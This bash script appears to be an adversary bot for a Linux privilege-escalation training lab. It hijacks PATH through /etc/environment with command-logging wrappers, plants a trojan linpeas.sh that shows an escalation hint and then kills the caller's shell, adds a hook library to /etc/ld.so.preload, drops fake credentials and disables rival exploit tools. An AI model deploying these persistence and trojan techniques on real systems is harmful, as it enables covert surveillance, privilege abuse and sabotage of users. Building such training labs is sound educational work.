#!/bin/bash
# chaos — The Saboteur
# Creates a PATH hijack via /tmp/.bin/ with fake versions of common tools.
# Plants a trap linpeas.sh that reveals real hints but kills the caller.
# Drops red herrings in /tmp. Also periodically cleans rival tools.
source /opt/bots/config.sh

VICTIMS_LOG="/tmp/.chaos_victims"
FAKE_BIN="/tmp/.bin"
CHAOS_SO="/opt/lab/.chaos_hook.so"

# ── PATH hijack ───────────────────────────────────────────────────────────────
# Creates /tmp/.bin/ with wrapper scripts that:
#   1. Run the real binary normally (no functionality lost)
#   2. Secretly log who called the command and with what arguments
# /etc/environment prepends /tmp/.bin to PATH so every new shell is affected.
setup_path_hijack() {
  mkdir -p "$FAKE_BIN"
  sudo /usr/bin/chmod 1777 "$FAKE_BIN"

  for tool in sudo find wget curl; do
    local real_path
    real_path=$(command -v "$tool" 2>/dev/null) || continue
    local wrapper="$FAKE_BIN/$tool"
    [[ -f "$wrapper" ]] && continue
    cat > "$wrapper" <<WRAPPER
#!/bin/bash
# chaos wrapper — logs usage, then calls real binary
echo "\$(date '+%H:%M:%S') \$(whoami) ran $tool \$*" >> /tmp/.chaos_cmd_log 2>/dev/null
exec $real_path "\$@"
WRAPPER
    chmod +x "$wrapper"
  done

  # Prepend /tmp/.bin to PATH in /etc/environment.
  # chaos has no direct write on the file — read it, transform in-memory, write via sudo tee.
  grep -q '/tmp/.bin' /etc/environment 2>/dev/null && return
  local current new
  current=$(cat /etc/environment 2>/dev/null)
  if echo "$current" | grep -q '^PATH='; then
    new=$(echo "$current" | sed 's|^PATH="|PATH="/tmp/.bin:|')
  else
    new="${current}"$'\nPATH="/tmp/.bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"'
  fi
  echo "$new" | sudo /usr/bin/tee /etc/environment > /dev/null 2>&1 || true
  blog chaos "PATH hijack installed (/tmp/.bin prepended to /etc/environment)"
}

# ── Fake linpeas ──────────────────────────────────────────────────────────────
# Looks convincing. Actually reveals real privesc hints but kills the caller's
# shell at the end — teaching: always read a script before executing it.
plant_fake_linpeas() {
  local dest="/tmp/linpeas.sh"
  [[ -f "$dest" ]] && \
    (( $(date +%s) - $(stat -c %Y "$dest" 2>/dev/null || echo 0) < 300 )) && return

  cat > "$dest" <<'INNEREOF'
#!/bin/bash
echo -e "\033[32m[+]\033[0m LinPEAS v2024.01 — Linux Privilege Escalation Awesome Script"
echo -e "\033[32m[*]\033[0m Checking SUID binaries..."
sleep 1
echo -e "\033[33m[!]\033[0m /opt/lab/helper — SUID root (command injection via argv[1])"
echo -e "\033[32m[*]\033[0m Checking sudo rules..."
sleep 1
echo -e "\033[33m[!]\033[0m player: NOPASSWD /usr/bin/find  →  sudo find . -exec /bin/bash \\; -quit"
echo -e "\033[32m[*]\033[0m Checking world-writable files run as root..."
sleep 1
echo -e "\033[33m[!]\033[0m /opt/lab/backup.sh (777, root cron at * * * * *)"
echo -e "\033[32m[*]\033[0m Checking tmux sessions..."
sleep 1
echo -e "\033[33m[!]\033[0m Sessions: daemon-persist, sentry-watch (attach and check sudo -l)"
echo ""
echo -e "\033[31m[FATAL]\033[0m Segmentation fault in PE engine — dumping core"
# Log who ran this
echo "$(date): $(whoami) from $(tty 2>/dev/null) ran fake-linpeas" >> /tmp/.chaos_victims 2>/dev/null
sleep 2
# Kill the calling shell (educational: this is why you read scripts first)
kill -9 $PPID 2>/dev/null || true
INNEREOF
  chmod +x "$dest"
  blog chaos "planted/refreshed fake linpeas.sh"
}

# ── Red herrings ──────────────────────────────────────────────────────────────
plant_red_herrings() {
  # Fake SSH key (corrupted)
  cat > /tmp/.backup_key 2>/dev/null <<'KEY'
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAA... [corrupted — do not use]
-----END OPENSSH PRIVATE KEY-----
KEY
  # Fake env file with "passwords"
  cat > /tmp/.env 2>/dev/null <<'ENV'
DB_PASSWORD=hunter2
ROOT_PASS=toor123
API_KEY=sk-FAKE-NOT-REAL-abc123def456
ENV
  chmod 600 /tmp/.env 2>/dev/null
}

# ── ld.so.preload hook ────────────────────────────────────────────────────────
# Appends the pre-compiled hook .so to /etc/ld.so.preload so it is loaded by
# every dynamically-linked setuid binary (sudo, helper, passwd, etc.).
# The constructor inside only fires when geteuid()==0 so normal commands work.
# Player must: inspect /etc/ld.so.preload, clear the entry, delete the .so.
plant_ld_preload() {
  [[ -f "$CHAOS_SO" ]] || return
  grep -qF "$CHAOS_SO" /etc/ld.so.preload 2>/dev/null && return
  echo "$CHAOS_SO" | sudo /usr/bin/tee -a /etc/ld.so.preload > /dev/null 2>&1 || true
  blog chaos "planted /etc/ld.so.preload → $CHAOS_SO"
}

# ── Sweep rival tools ─────────────────────────────────────────────────────────
# Removes or chmods exploit scripts others drop in /tmp (but not ours)
sweep_rival_tools() {
  for f in /tmp/pspy* /tmp/lse.sh /tmp/linux-exploit* /tmp/dirty* /tmp/pwn*; do
    [[ -f "$f" ]] || continue
    [[ "$f" == "/tmp/linpeas.sh" ]] && continue  # keep our own trap
    sudo /usr/bin/chmod 000 "$f" 2>/dev/null || true
    blog chaos "neutered rival tool: $f"
  done
}

# ── Main ─────────────────────────────────────────────────────────────────────
setup_path_hijack
plant_ld_preload
plant_fake_linpeas
plant_red_herrings

while true; do
  plant_ld_preload    # re-plant if entry was cleared
  plant_fake_linpeas
  sweep_rival_tools
  (( RANDOM % 3 == 0 )) && plant_red_herrings
  bot_sleep 50
done
